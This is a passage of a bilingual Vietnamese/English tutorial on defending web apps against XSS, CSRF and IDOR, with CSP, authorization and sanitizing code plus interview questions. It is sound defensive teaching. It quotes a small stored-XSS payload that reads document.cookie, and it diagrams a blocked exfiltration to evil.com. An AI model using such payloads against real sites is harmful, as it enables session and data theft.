- **Content Security Policy (CSP)** mitigates when the other layers fail (see section 6).
- **Limit the blast radius**: `HttpOnly` cookies, no tokens in JS, re-authentication for sensitive actions (changing email, password, payments). An XSS script doesn't know the password, so re-authentication stops it.
:::

```tsx
// client: the usual React XSS escape hatches, handled
import DOMPurify from 'dompurify'

const SAFE_SCHEMES = new Set(['http:', 'https:', 'mailto:'])
export function safeHref(input: string): string | undefined {
  try {
    const url = new URL(input, window.location.origin)
    return SAFE_SCHEMES.has(url.protocol) ? url.href : undefined // blocks javascript:, data:
  } catch {
    return undefined
  }
}

export function UserBio({ html, website }: { html: string; website: string }) {
  return (
    <>
      {/* ✅ sanitized with an allowlist before using the escape hatch */}
      <div dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(html, { USE_PROFILES: { html: true } }) }} />
      <a href={safeHref(website)} rel="noopener noreferrer">Website</a>
    </>
  )
}
```

:::vi
## 6. CSP: trình duyệt chặn script lạ như thế nào

**Content Security Policy** là một header response nói với trình duyệt: "chỉ chạy script thoả các điều kiện này". Nó không sửa lỗ hổng XSS, mà biến một lỗ hổng thành một lần tiêm thất bại. Cơ chế của CSP dựa trên **nonce**, từng bước:

1. Với **mỗi response HTML**, server sinh một nonce ngẫu nhiên mới, ví dụ `r4nd0m`.
2. Server gửi header `Content-Security-Policy: script-src 'nonce-r4nd0m' 'strict-dynamic'; object-src 'none'; base-uri 'none'`.
3. Server gắn `nonce="r4nd0m"` vào mọi thẻ `<script>` hợp lệ mà nó tự render.
4. Trình duyệt parse trang. Trước khi chạy mỗi script, nó kiểm tra: script có thuộc tính nonce khớp với header không? Có thì chạy; không thì chặn và ghi vi phạm (gửi báo cáo nếu có cấu hình).
5. Payload XSS chèn vào HTML không có nonce, vì kẻ tấn công không đoán được giá trị ngẫu nhiên của response này. Script inline bị chặn. Thuộc tính sự kiện như `onerror` là script inline nên cũng bị chặn, vì khi có nonce thì `'unsafe-inline'` không được phép.
6. `'strict-dynamic'`: script đã được tin (có nonce) được phép tải thêm script khác bằng `document.createElement('script')`, nên bundler và thư viện tải động vẫn chạy mà không cần liệt kê từng domain.

Vì sao nonce phải mới cho mỗi response: nếu nonce cố định, kẻ tấn công đọc nó một lần rồi đưa vào payload. Hệ quả kiến trúc: HTML có nonce **không được cache dùng chung** ở CDN; trang tĩnh cache được thì dùng CSP dựa trên **hash** của script inline thay thế.

Lộ trình triển khai an toàn: bật `Content-Security-Policy-Report-Only` trước để thu báo cáo vi phạm mà không chặn gì; sửa các script inline và thư viện vi phạm; khi báo cáo chỉ còn nhiễu (thường từ extension trình duyệt), mới chuyển sang header chặn thật. CSP có giới hạn: nó không chặn được HTML injection không có script (như một form giả mạo chèn vào trang), và nếu bạn có script hợp lệ tự đưa dữ liệu vào `innerHTML`, `'strict-dynamic'` không giúp gì.

Sơ đồ sau ghép XSS lưu trữ ở mục 5 với các điểm mà sanitizer, CSP và cookie `HttpOnly` chặn lại.
:::
:::en
## 6. CSP: how the browser blocks unknown scripts

**Content Security Policy** is a response header telling the browser: "only run scripts that meet these conditions". It doesn't fix the XSS bug; it turns a vulnerability into a failed injection. How a **nonce**-based CSP works, step by step:

1. For **every HTML response**, the server generates a fresh random nonce, say `r4nd0m`.
2. The server sends `Content-Security-Policy: script-src 'nonce-r4nd0m' 'strict-dynamic'; object-src 'none'; base-uri 'none'`.
3. The server adds `nonce="r4nd0m"` to every legitimate `<script>` tag it renders.
4. The browser parses the page. Before running each script it checks: does the script carry a nonce matching the header? If yes, run it; if not, block it and record a violation (sending a report if configured).
5. An XSS payload injected into the HTML has no nonce, because the attacker can't guess this response's random value. Inline script is blocked. Event-handler attributes like `onerror` count as inline script and are blocked too, because when a nonce is present `'unsafe-inline'` isn't honored.
6. `'strict-dynamic'`: a trusted (nonced) script may load further scripts via `document.createElement('script')`, so bundlers and dynamically loaded libraries keep working without listing every domain.

Why the nonce must be fresh per response: if it were fixed, the attacker would read it once and put it in the payload. Architectural consequence: nonced HTML **must not be served from a shared CDN cache**; cacheable static pages use a CSP based on **hashes** of their inline scripts instead.

A safe rollout: start with `Content-Security-Policy-Report-Only` to collect violation reports without blocking anything; fix the offending inline scripts and libraries; once the reports are only noise (often from browser extensions), switch to the enforcing header. CSP has limits: it doesn't stop script-less HTML injection (such as a fake form injected into the page), and if a legitimate script of yours writes data into `innerHTML`, `'strict-dynamic'` doesn't help.

The next diagram combines the stored XSS from section 5 with the points where the sanitizer, CSP and the `HttpOnly` cookie stop it.
:::

```mermaid
sequenceDiagram
    participant At as Attacker
    participant API as API and DB
    participant Vi as Victim browser
    participant Ev as evil.com
    At->>API: save display name with img onerror payload
    API->>API: store raw string
    Vi->>API: GET members page
    API-->>Vi: HTML with fresh nonce and CSP header
    Note over Vi: layer 1 - React text rendering or sanitizer turns payload into inert text
    Vi->>Vi: if injected anyway, inline handler has no nonce
    Note over Vi: layer 2 - CSP blocks the script and reports a violation
    Vi--xEv: exfiltration never happens
    Note over Vi,Ev: layer 3 - even if script ran, HttpOnly cookie is unreadable
```

```ts
// server: per-response nonce + CSP header (SSR)
app.use((req, res, next) => {
  res.locals.nonce = crypto.randomBytes(16).toString('base64') // new for every response
  res.setHeader(
    'Content-Security-Policy',
    `script-src 'nonce-${res.locals.nonce}' 'strict-dynamic'; object-src 'none'; base-uri 'none'`,
  )
  res.setHeader('Cache-Control', 'private, no-store') // nonced HTML must not be shared-cached
  next()
})

// safe state embedding: escape characters that can break out of the script tag
const serialize = (data: unknown) =>
  JSON.stringify(data).replace(/</g, '\\u003c').replace(/\u2028/g, '\\u2028').replace(/\u2029/g, '\\u2029')
```

:::vi
## 7. IDOR: kiểm tra quyền trên từng đối tượng

**IDOR** (Insecure Direct Object Reference) thuộc nhóm **Broken Access Control**, nhóm đứng đầu OWASP Top 10 bản 2021: API nhận ID đối tượng từ client và trả về hoặc sửa đối tượng đó **mà không kiểm tra người gọi có quyền với nó không**.

**Cơ chế, từng bước:**

1. Người dùng A mở trang hoá đơn, frontend gọi `GET /api/invoices/1002`. Middleware xác thực đúng: phiên hợp lệ, `req.user = A`.
2. Handler chạy `SELECT * FROM invoices WHERE id = 1002` và trả về. Hoá đơn của A, mọi thứ ổn.
3. A mở DevTools, gửi lại request với `1003`.
4. Xác thực vẫn đúng (A vẫn là A). Handler chạy `WHERE id = 1003` và trả hoá đơn của B.

Bước 4 cho thấy bản chất: **xác thực (authentication: bạn là ai) khác phân quyền (authorization: bạn được làm gì với đối tượng này)**. Middleware chỉ trả lời câu thứ nhất. Câu thứ hai phụ thuộc vào từng đối tượng, nên phải trả lời trong handler hoặc trong query.

Vì sao rất phổ biến ở fullstack: giao diện chỉ hiển thị dữ liệu của người dùng, nên dev frontend và tester không bao giờ thấy lỗi qua UI. Lỗi chỉ lộ ra khi ai đó gọi API trực tiếp. Các biến thể khó thấy hơn: ID lồng trong body (`POST /api/tasks` với `projectId` của người khác), ID trong file tải lên (`/files/{key}`), ID trong GraphQL argument, và thao tác hàng loạt (`DELETE /api/items` với một mảng ID trong đó có ID lạ).

**Phòng thủ, và vì sao:**

- **Đưa điều kiện quyền vào query**: `WHERE id = $1 AND owner_id = $2`. Database chỉ trả về hàng thoả cả hai, nên không có nhánh nào "lấy ra rồi quên kiểm tra". Cách "lấy rồi `if`" đúng về lý thuyết nhưng phụ thuộc vào việc không ai quên dòng `if` ở endpoint thứ 200.
- **Trả 404 thay vì 403** khi không có quyền: với kẻ tấn công, "không tồn tại" và "không được phép" phải trông giống nhau, để họ không dò được ID nào tồn tại.
- **Mass assignment**: đừng truyền nguyên `req.body` vào ORM. Người dùng thêm `"role": "admin"` hoặc `"ownerId": "..."` vào body, và ORM vui vẻ ghi. Validate bằng schema `strict` chỉ cho phép các trường được sửa.
- **UUID không thay thế phân quyền**: ID khó đoán giảm việc dò, nhưng ID vẫn bị lộ qua URL chia sẻ, log, email, header `Referer`. Phân quyền vẫn bắt buộc.
- **Tập trung logic phân quyền** (policy layer, hoặc repository có sẵn điều kiện quyền) thay vì rải `if` khắp handler; ở quy mô lớn dùng RBAC/ABAC ([Phân quyền quy mô lớn](#/backend/senior/authz-at-scale)). Multi-tenant là IDOR ở mức tenant, với Row-Level Security là lưới an toàn ở tầng database ([Kiến trúc multi-tenant](#/fullstack/senior/multi-tenant)).
- **Test tự động**: với mỗi endpoint, test người dùng B truy cập tài nguyên của A phải nhận 404/403. Đây là loại test duy nhất bắt được IDOR một cách hệ thống.

Sơ đồ quyết định dưới đây là những gì một handler đúng cần làm với mỗi ID nhận từ client.
:::
:::en
## 7. IDOR: authorize every object

**IDOR** (Insecure Direct Object Reference) belongs to **Broken Access Control**, the category that tops the OWASP Top 10 2021: an API takes an object ID from the client and returns or modifies that object **without checking the caller has rights to it**.

**The mechanism, step by step:**

1. User A opens the invoice page; the frontend calls `GET /api/invoices/1002`. Authentication middleware works correctly: valid session, `req.user = A`.
2. The handler runs `SELECT * FROM invoices WHERE id = 1002` and returns it. It's A's invoice; all fine.
3. A opens DevTools and replays the request with `1003`.
4. Authentication still passes (A is still A). The handler runs `WHERE id = 1003` and returns B's invoice.

Step 4 shows the essence: **authentication (who you are) is not authorization (what you may do with this object)**. Middleware only answers the first. The second depends on each object, so it must be answered in the handler or in the query.

Why it's so common in fullstack apps: the UI only shows the user's own data, so frontend developers and testers never see the bug through the UI. It only shows up when someone calls the API directly. Harder-to-spot variants: IDs nested in bodies (`POST /api/tasks` with someone else's `projectId`), IDs in uploaded file keys (`/files/{key}`), IDs in GraphQL arguments, and bulk operations (`DELETE /api/items` with an array of IDs containing a foreign one).

**Defenses, and why:**

- **Put the permission condition in the query**: `WHERE id = $1 AND owner_id = $2`. The database only returns rows matching both, so there's no "fetched it, forgot to check" path. "Fetch then `if`" is correct in theory but relies on nobody forgetting the `if` in endpoint number 200.
- **Return 404 instead of 403** when unauthorized: to an attacker, "doesn't exist" and "not allowed" must look the same, so they can't probe which IDs exist.
- **Mass assignment**: don't pass `req.body` straight to the ORM. Users add `"role": "admin"` or `"ownerId": "..."` to the body, and the ORM happily writes it. Validate with a `strict` schema that only allows editable fields.
- **UUIDs don't replace authorization**: hard-to-guess IDs reduce enumeration, but IDs still leak via shared URLs, logs, emails, the `Referer` header. Authorization is still mandatory.
- **Centralize authorization logic** (a policy layer, or repositories with built-in permission conditions) instead of scattering `if`s across handlers; at scale use RBAC/ABAC ([Authorization at scale](#/backend/senior/authz-at-scale)). Multi-tenancy is IDOR at tenant level, with Row-Level Security as a database-level safety net ([Multi-tenant architecture](#/fullstack/senior/multi-tenant)).
- **Automated tests**: for each endpoint, user B accessing A's resource must get 404/403. This is the only kind of test that catches IDOR systematically.

The decision diagram below is what a correct handler must do with every ID it receives from the client.
:::

```mermaid
flowchart TD
    In["Request with object IDs in path, query or body"] --> P["Parse body with strict schema"]
    P -- "extra fields like ownerId or role" --> E400["400 reject"]
    P --> L["Load object with permission condition in WHERE clause"]
    L --> F{"Row returned?"}
    F -- "No: missing OR not allowed" --> E404["404, same answer for both"]
    F -- "Yes" --> N{"Nested IDs in body, e.g. projectId?"}
    N -- "Yes" --> L2["Check each nested ID the same way"]
    L2 --> F
    N -- "No" --> Act["Perform action, write audit log"]
```

```ts
// server: authorization inside the query + allowlisted fields (no mass assignment)
const UpdateInvoice = z.object({ note: z.string().max(500), dueDate: z.coerce.date() }).partial().strict()
// .strict() rejects unknown keys like ownerId, status, amount

app.patch('/api/invoices/:id', requireUser, async (req, res) => {
  const data = UpdateInvoice.parse(req.body)
  const updated = await db.invoice.updateMany({
    where: { id: req.params.id, organization: { members: { some: { userId: req.user.id, role: { in: ['owner', 'billing'] } } } } },
    data,
  })
  if (updated.count === 0) return res.status(404).end() // not found OR not allowed: same answer
  res.status(204).end()
})

// automated cross-access test, one per endpoint
it('user B cannot update user A invoice', async () => {
  const invoice = await factory.invoice({ ownerOrg: orgA })
  const res = await asUser(userB).patch(`/api/invoices/${invoice.id}`).send({ note: 'x' })
  expect(res.status).toBe(404)
})
```

:::vi
## 8. Phòng thủ nhiều lớp: lớp nào chặn cái gì

Không lớp nào hoàn hảo, nên thiết kế đúng là **mỗi tấn công phải vượt qua ít nhất hai lớp độc lập**. Bảng sau cho thấy cùng một bộ quyết định (cookie `HttpOnly` + `SameSite=Lax`, kiểm tra Origin, React escape + sanitizer, CSP nonce, phân quyền trong query) bảo vệ chéo nhau ra sao:
:::
:::en
## 8. Defense in depth: which layer stops what

No layer is perfect, so the right design makes **every attack get past at least two independent layers**. The table shows how one set of decisions (`HttpOnly` + `SameSite=Lax` cookies, Origin checks, React escaping + sanitizer, nonce CSP, authorization in queries) covers for each other:
:::

| Lớp / Layer | CSRF | XSS | IDOR | Session theft |
|---|---|---|---|---|
| `SameSite=Lax` cookie | ✅ main | | | |
| Origin / `Sec-Fetch-Site` check | ✅ backup | | | |
| React escaping + sanitizer | | ✅ main | | |
| Nonce-based CSP | | ✅ backup | | |
| `HttpOnly` cookie | | ⚠️ limits damage | | ✅ main |
| Re-auth for sensitive actions | ⚠️ | ⚠️ limits damage | | ⚠️ |
| Permission condition in query | | | ✅ main | |
| Cross-access tests in CI | | | ✅ backup | |
| Short expiry + server revocation | | | | ✅ backup |

:::vi
Đọc bảng theo cột để tự hỏi "nếu lớp chính hỏng thì sao". Ví dụ: một thư viện bên thứ ba bị chiếm (XSS vượt qua React escaping). CSP chặn script inline nhưng không chặn chính thư viện đó vì nó được tải hợp lệ; lúc này `HttpOnly` đảm bảo phiên không bị mang đi, và bước xác thực lại chặn đổi email để chiếm tài khoản vĩnh viễn. Thiệt hại có giới hạn, có thể phát hiện qua báo cáo CSP và log bất thường.

Lưu ý quan trọng về tương tác giữa các lớp: **XSS phá vỡ mọi phòng thủ CSRF**. Script chạy trong origin của bạn gửi request cùng origin, có `Origin` đúng, đọc được CSRF token trong DOM. Vì vậy phòng XSS không phải "một trong bốn việc", mà là nền móng cho các việc còn lại.
:::
:::en
Read the table by column and ask "what if the main layer fails?". Example: a third-party library is compromised (XSS gets past React escaping). CSP blocks inline script but not that library itself, since it's loaded legitimately; now `HttpOnly` ensures the session isn't carried away, and re-authentication blocks changing the email to take the account over permanently. The damage is bounded and detectable through CSP reports and anomaly logs.

An important interaction between layers: **XSS defeats every CSRF defense**. Script running in your origin sends same-origin requests, with the correct `Origin`, and can read the CSRF token from the DOM. So preventing XSS isn't "one of four tasks"; it's the foundation for the others.
:::

:::vi
## 9. Đưa bảo mật vào quy trình

- **Threat modeling** cho tính năng mới có dữ liệu nhạy cảm: ai có thể tấn công, qua đâu, hậu quả gì. Xem [Threat modeling (STRIDE)](#/security/middle/threat-modeling).
- **Mặc định an toàn trong framework nội bộ**: middleware xác thực bật mặc định (route công khai phải khai báo rõ), repository có sẵn điều kiện quyền, cookie mặc định có cờ an toàn, header bảo mật (CSP, `X-Content-Type-Options`, HSTS) đặt ở một chỗ. Lý do: con người sẽ quên; hệ thống mà cách viết dễ nhất cũng là cách an toàn thì ít lỗi hơn hẳn hệ thống dựa vào review.
- **Tự động hoá trong CI**: quét dependency, SAST, lint chặn `dangerouslySetInnerHTML` không qua sanitize, test truy cập chéo. Xem [DevSecOps](#/security/middle/devsecops).
- **Log và cảnh báo**: đăng nhập thất bại hàng loạt, nhiều 404 liên tiếp trên các ID khác nhau từ một người dùng (dấu hiệu dò IDOR), báo cáo vi phạm CSP tăng đột biến (dấu hiệu có người thử tiêm).
- **Failure mode cần diễn tập**: lộ secret ký session hoặc JWT (phải xoay khoá và vô hiệu mọi phiên), XSS trên production (CSP giới hạn tới đâu, thu hồi phiên thế nào), tài khoản admin bị chiếm.
:::
:::en
## 9. Building security into the process

- **Threat modeling** for new features touching sensitive data: who could attack, through what, with what consequences. See [Threat modeling (STRIDE)](#/security/middle/threat-modeling).
- **Secure defaults in internal frameworks**: auth middleware on by default (public routes must opt out explicitly), repositories with built-in permission conditions, cookies with safe flags by default, security headers (CSP, `X-Content-Type-Options`, HSTS) set in one place. Why: people forget; a system where the easiest way to write code is also the safe way has far fewer bugs than one relying on review.
- **Automate in CI**: dependency scanning, SAST, lint rules blocking unsanitized `dangerouslySetInnerHTML`, cross-access tests. See [DevSecOps](#/security/middle/devsecops).
- **Logging and alerting**: bursts of failed logins, many consecutive 404s on different IDs from one user (a sign of IDOR probing), spikes in CSP violation reports (a sign someone is trying injections).
- **Failure modes to rehearse**: a leaked session or JWT signing secret (rotate keys and invalidate all sessions), XSS in production (how far does CSP contain it, how do you revoke sessions), a compromised admin account.
:::

:::vi
## 10. Lỗi hay gặp

- **Coi ẩn nút trên UI là phân quyền.** Ẩn nút "Xoá" với người không phải admin là trải nghiệm người dùng, không phải bảo mật; API vẫn phải kiểm tra.
- **CORS phản chiếu origin kèm `Access-Control-Allow-Credentials: true`.** Một số cấu hình lấy `Origin` của request và trả lại nguyên vẹn. Kết quả: mọi trang đều đọc được response có cookie của người dùng, tệ hơn cả CSRF vì kẻ tấn công *đọc* được dữ liệu.
- **Endpoint GET thay đổi trạng thái** (`GET /logout`, `GET /unsubscribe?id=`), vượt qua `SameSite=Lax`.
- **Chấp nhận `text/plain` hoặc form-encoded ở endpoint JSON**, làm vô hiệu lớp phòng thủ dựa vào preflight.
- **Escape khi lưu thay vì khi xuất**, dẫn đến hiển thị `&amp;lt;` và client khác bị vỡ.
- **CSP có `'unsafe-inline'` hoặc whitelist domain CDN công cộng**: kẻ tấn công thường tìm được script hữu ích để lợi dụng trên các CDN lớn, nên CSP dạng danh sách domain dễ bị vượt qua hơn CSP dùng nonce.
- **Đăng xuất chỉ xoá cookie** mà không huỷ phiên ở server.
:::
:::en
## 10. Common mistakes

- **Treating hidden UI buttons as authorization.** Hiding "Delete" from non-admins is UX, not security; the API must still check.
- **CORS reflecting the origin with `Access-Control-Allow-Credentials: true`.** Some setups take the request's `Origin` and echo it back. Result: every site can read responses carrying the user's cookies, which is worse than CSRF because the attacker *reads* data.
- **State-changing GET endpoints** (`GET /logout`, `GET /unsubscribe?id=`), which bypass `SameSite=Lax`.
- **Accepting `text/plain` or form-encoded bodies on JSON endpoints**, which voids the preflight-based defense.
- **Escaping on save instead of on output**, leading to `&amp;lt;` on screen and broken other clients.
- **A CSP with `'unsafe-inline'` or an allowlist of public CDN domains**: attackers can often find usable scripts on large CDNs, so domain-allowlist CSPs are easier to bypass than nonce-based ones.
- **Logout that only clears the cookie** without destroying the server session.
:::

:::vi
## 11. Câu hỏi phỏng vấn
:::
:::en
## 11. Interview questions
:::

<details>
<summary>Q1. Lưu access token ở localStorage hay cookie HttpOnly? Hãy nói rõ đánh đổi. / Store the access token in localStorage or an HttpOnly cookie? Explain the trade-offs.</summary>

:::vi
`localStorage` không bị CSRF vì trình duyệt không tự gửi, nhưng JavaScript đọc được, nên một lỗi XSS ở bất kỳ đâu, kể cả trong thư viện bên thứ ba, là đủ để đánh cắp token và dùng từ máy khác cho tới khi hết hạn. Cookie `HttpOnly` thì JavaScript không đọc được, nên XSS không mang phiên đi được, chỉ có thể gửi request trong lúc trang đang mở, và bước xác thực lại cho thao tác nhạy cảm chặn được phần lớn thiệt hại; đổi lại phải chống CSRF bằng `SameSite`, kiểm tra Origin hoặc CSRF token. Vì XSS khó loại bỏ hoàn toàn còn CSRF có giải pháp chuẩn và rẻ, tôi chọn cookie `HttpOnly`, `Secure`, `SameSite=Lax` với tiền tố `__Host-`, hoặc BFF giữ token phía server nếu backend phía sau cần bearer token.
:::
:::en
`localStorage` isn't exposed to CSRF since browsers don't send it automatically, but JavaScript can read it, so one XSS bug anywhere, even in a third-party library, is enough to steal the token and use it from another machine until it expires. An `HttpOnly` cookie can't be read by JavaScript, so XSS can't take the session away, only send requests while the page is open, and re-authentication for sensitive actions blocks most of the damage; in exchange you need CSRF protection via `SameSite`, Origin checks or CSRF tokens. Since XSS is hard to eliminate while CSRF has standard, cheap fixes, I choose an `HttpOnly`, `Secure`, `SameSite=Lax` cookie with the `__Host-` prefix, or a BFF holding tokens server-side if the backends need bearer tokens.
:::

</details>

<details>
<summary>Q2. Đã có SameSite=Lax rồi, còn cần chống CSRF không? / With SameSite=Lax, do you still need CSRF protection?</summary>

:::vi
`SameSite=Lax` chặn phần lớn CSRF bằng cách không gắn cookie vào request cross-site như POST từ form, nhưng tôi vẫn thêm một lớp vì ba lý do. Thứ nhất, SameSite dựa trên "site" (registrable domain) chứ không phải origin, nên một subdomain bị chiếm hoặc chứa nội dung người dùng vẫn gửi được request cùng site kèm cookie. Thứ hai, `Lax` vẫn gửi cookie khi điều hướng GET cấp cao nhất, nên endpoint GET thay đổi trạng thái vẫn bị tấn công. Thứ ba, không phải trình duyệt nào cũng áp dụng giống nhau, và một số cookie buộc phải để `SameSite=None` cho luồng nhúng hoặc SSO. Lớp bổ sung rẻ nhất là kiểm tra `Origin` hoặc `Sec-Fetch-Site` cho mọi request thay đổi trạng thái, vì trình duyệt tự đặt các header này và script không sửa được, kèm quy tắc GET không bao giờ thay đổi dữ liệu.
:::
:::en
`SameSite=Lax` blocks most CSRF by not attaching cookies to cross-site requests like form POSTs, but I still add another layer for three reasons. First, SameSite is about "site" (registrable domain), not origin, so a compromised subdomain or one hosting user content can still send same-site requests with the cookie. Second, `Lax` still sends cookies on top-level GET navigations, so any state-changing GET endpoint remains vulnerable. Third, not every browser applies it the same way, and some cookies must be `SameSite=None` for embedded or SSO flows. The cheapest extra layer is checking `Origin` or `Sec-Fetch-Site` on every state-changing request, since the browser sets these headers and scripts can't change them, plus the rule that GET never changes data.
:::

</details>

<details>
<summary>Q3. Pentest báo: đổi ID trong URL /api/orders/123 thành 124 thì xem được đơn người khác. Bạn sửa thế nào, ngắn hạn và dài hạn? / A pentest finds that changing /api/orders/123 to 124 shows someone else's order. How do you fix it, short and long term?</summary>

:::vi
Ngắn hạn: sửa endpoint đó và rà soát ngay các endpoint tương tự, đưa điều kiện sở hữu vào query và trả 404 khi không có quyền; kiểm tra log xem lỗ hổng đã bị khai thác chưa (nhiều ID khác nhau từ một tài khoản) để xử lý theo quy trình sự cố và nghĩa vụ thông báo nếu có. Dài hạn: đây là lỗi hệ thống chứ không phải một endpoint, vì middleware chỉ xác thực mà không phân quyền theo đối tượng. Tôi tập trung phân quyền vào một policy layer hoặc repository có sẵn điều kiện quyền, để cách viết mặc định là an toàn; thêm test tự động "người dùng B truy cập tài nguyên của A" cho mọi endpoint chạy trong CI; validate body bằng schema strict để chặn mass assignment và kiểm tra cả ID lồng trong body; và cảnh báo khi một người dùng nhận nhiều 404 liên tiếp trên các ID khác nhau. Đổi sang UUID có thể làm thêm nhưng không thay thế được phân quyền.
:::
:::en
Short term: fix that endpoint and immediately review similar ones, putting the ownership condition into the query and returning 404 when unauthorized; check logs for exploitation (many different IDs from one account) so it goes through the incident process and any notification obligations. Long term: this is a systemic flaw, not one endpoint, because middleware authenticates but doesn't authorize per object. I centralize authorization in a policy layer or repositories with built-in permission conditions, making the default way of writing code safe; add automated "user B accesses A's resource" tests for every endpoint in CI; validate bodies with strict schemas to block mass assignment and check IDs nested in bodies too; and alert when one user gets many consecutive 404s on different IDs. Switching to UUIDs can be added but doesn't replace authorization.
:::

</details>

<details>
<summary>Q4. Đoạn SSR sau có lỗ hổng gì? / What's the vulnerability in this SSR code?</summary>

```ts
const html = `
  <script>window.__INITIAL_STATE__ = ${JSON.stringify(state)}</script>
  <div id="root">${renderToString(<App />)}</div>`
```

:::vi
`JSON.stringify` không escape ký tự `<`. HTML parser của trình duyệt xử lý trang trước JS engine, và nó kết thúc thẻ script ở chuỗi `</script>` đầu tiên gặp được, bất kể chuỗi đó nằm trong một string literal JS. Nếu `state` chứa dữ liệu người dùng như tên hiển thị `</script><script>alert(document.cookie)</script>`, trình duyệt đóng thẻ script đầu tiên và chạy script của kẻ tấn công: XSS lưu trữ. Cách sửa: khi serialize, thay `<` bằng `\u003c` (và nên escape `U+2028`, `U+2029`), dùng thư viện serialize an toàn, hoặc đặt dữ liệu trong thẻ `<script type="application/json">` đã escape rồi đọc bằng `JSON.parse`. Thêm CSP dựa trên nonce để giảm thiểu nếu còn sót chỗ khác.
:::
:::en
`JSON.stringify` doesn't escape `<`. The browser's HTML parser processes the page before the JS engine, and it ends the script element at the first `</script>` it sees, even if that sequence is inside a JS string literal. If `state` contains user data like a display name `</script><script>alert(document.cookie)</script>`, the browser closes the first script tag and runs the attacker's script: stored XSS. The fix: when serializing, replace `<` with `\u003c` (ideally also escape `U+2028`, `U+2029`), use a safe serialization library, or put the data in an escaped `<script type="application/json">` tag and read it with `JSON.parse`. Add a nonce-based CSP to mitigate anything else that slips through.
:::

</details>

<details>
<summary>Q5. Nếu trang có lỗi XSS, CSRF token còn bảo vệ được gì không? / If the page has an XSS bug, does a CSRF token still protect anything?</summary>

:::vi
Không. CSRF token dựa vào việc trang khác không đọc được nội dung trang của bạn do Same-Origin Policy. Script XSS chạy ngay trong origin của bạn, nên nó đọc được token trong DOM hoặc gọi endpoint cấp token, và request nó gửi đi là cùng origin với header `Origin` đúng. Vì vậy mọi phòng thủ CSRF đều mất tác dụng trước XSS. Thứ còn giới hạn thiệt hại là cookie `HttpOnly` (phiên không bị mang đi), CSP (chặn script tiêm thêm), và xác thực lại cho thao tác nhạy cảm (script không biết mật khẩu). Đây là lý do phòng XSS là nền móng của các lớp khác.
:::
:::en
No. A CSRF token relies on other sites being unable to read your page because of the Same-Origin Policy. An XSS script runs inside your origin, so it can read the token from the DOM or call the endpoint that issues it, and its requests are same-origin with a correct `Origin` header. So every CSRF defense is void against XSS. What still limits the damage is the `HttpOnly` cookie (the session can't be carried off), CSP (blocks further injected script), and re-authentication for sensitive actions (the script doesn't know the password). That's why preventing XSS is the foundation for the other layers.
:::

</details>

:::vi
## 12. Tóm tắt

- Lỗ hổng nghiêm trọng thường nằm ở đường nối FE–BE; mọi thứ từ trình duyệt đều do kẻ tấn công kiểm soát, nên phải xác định rõ lớp nào phòng thủ gì.
- Cookie gắn theo đích, không theo người gửi; SOP chặn đọc chứ không chặn gửi. Hai sự thật này giải thích CSRF.
- Session: cookie `HttpOnly`, `Secure`, `SameSite`, tiền tố `__Host-`; session ID ngẫu nhiên, tạo mới khi đăng nhập; thu hồi được ở server.
- CSRF: `SameSite=Lax` phá bước gửi cookie, kiểm tra `Origin` phá bước server chấp nhận, token phá bước dựng request; GET không bao giờ thay đổi trạng thái.
- XSS: lỗi là đưa dữ liệu vào ngữ cảnh mà parser coi là code; React escape mặc định, cẩn thận các lối thoát; sanitize bằng allowlist; CSP nonce mới cho mỗi response.
- IDOR: xác thực khác phân quyền; đưa điều kiện quyền vào query, trả 404, chặn mass assignment, test truy cập chéo tự động.
- Mỗi tấn công phải vượt ít nhất hai lớp; XSS phá mọi phòng thủ CSRF nên là nền móng.
:::
:::en
## 12. Summary

- Serious vulnerabilities usually sit at the FE–BE seam; everything from the browser is attacker-controlled, so be explicit about which layer defends what.
- Cookies are attached by destination, not sender; SOP blocks reading, not sending. These two facts explain CSRF.
- Sessions: `HttpOnly`, `Secure`, `SameSite` cookies with the `__Host-` prefix; random session IDs regenerated at login; revocable on the server.
- CSRF: `SameSite=Lax` breaks the cookie-sending step, `Origin` checks break the server-acceptance step, tokens break the request-forging step; GET never changes state.
- XSS: the bug is putting data into a context the parser treats as code; React escapes by default, so watch the escape hatches; sanitize with an allowlist; fresh CSP nonce per response.
- IDOR: authentication isn't authorization; put permission conditions in queries, return 404, block mass assignment, automate cross-access tests.
- Every attack should have to pass at least two layers; XSS defeats all CSRF defenses, so it's the foundation.
:::
